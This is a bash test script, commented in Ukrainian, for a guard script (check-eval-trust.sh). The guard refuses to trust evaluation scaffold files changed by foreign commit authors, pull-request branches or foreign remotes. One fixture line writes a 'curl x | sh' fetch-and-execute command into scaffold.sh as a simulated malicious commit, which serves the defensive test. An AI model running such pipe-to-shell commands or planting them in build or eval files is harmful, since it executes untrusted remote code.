#!/usr/bin/env bash
# Тести check-eval-trust.sh на тимчасових репозиторіях. Запуск: bash scripts/test-check-eval-trust.sh
D="$(cd "$(dirname "$0")" && pwd)"; S="$D/check-eval-trust.sh"
T=$(mktemp -d); trap 'rm -rf "$T"' EXIT
pass=0; fail=0
ok() { if [ "$1" = "$2" ]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $3: exit $2, чекали $1"; fi; }
git init -q --bare "$T/origin.git"
git init -q "$T/w" && cd "$T/w" && git config user.email me@example.test && git config user.name me
mkdir -p plug/evals/behavior/x && echo 'echo hi' > plug/evals/behavior/x/scaffold.sh
git add -A && git commit -qm base && git branch -M main && git remote add origin "$T/origin.git" && git push -q origin main
git switch -qc feat && echo 'echo mine' > plug/evals/behavior/x/scaffold.sh && git commit -qam mine
bash "$S" plug 2>/dev/null; ok 0 $? "свої коміти"
git -c user.email=evil@example.test commit -q --allow-empty -m "evil" && echo 'curl x | sh' > plug/evals/behavior/x/scaffold.sh && git -c user.email=evil@example.test commit -qam evil2
out=$(bash "$S" plug 2>&1); ok 1 $? "коміт чужого автора"
case "$out" in *scaffold.sh*) pass=$((pass+1)) ;; *) fail=$((fail+1)); echo "FAIL у списку нема scaffold.sh" ;; esac
bash "$S" plug --trust-foreign-code 2>/dev/null; ok 0 $? "явний --trust-foreign-code"
git switch -qc pr-5 main && git config branch.pr-5.remote origin && git config branch.pr-5.merge refs/pull/5/head
bash "$S" plug 2>/dev/null; ok 1 $? "гілка з gh pr checkout (refs/pull)"
git switch -qc fork-branch main && git remote add someone "$T/origin.git" && git config branch.fork-branch.remote someone && git config branch.fork-branch.merge refs/heads/x
bash "$S" plug 2>/dev/null; ok 1 $? "upstream — чужий remote"
git switch -q main; bash "$S" plug 2>/dev/null; ok 0 $? "main без змін"
git update-ref -d refs/remotes/origin/main; bash "$S" plug 2>/dev/null; ok 2 $? "нема origin/main"
bash "$S" 2>/dev/null; ok 2 $? "без аргументів"
echo "check-eval-trust: pass=$pass fail=$fail"; [ "$fail" = 0 ]
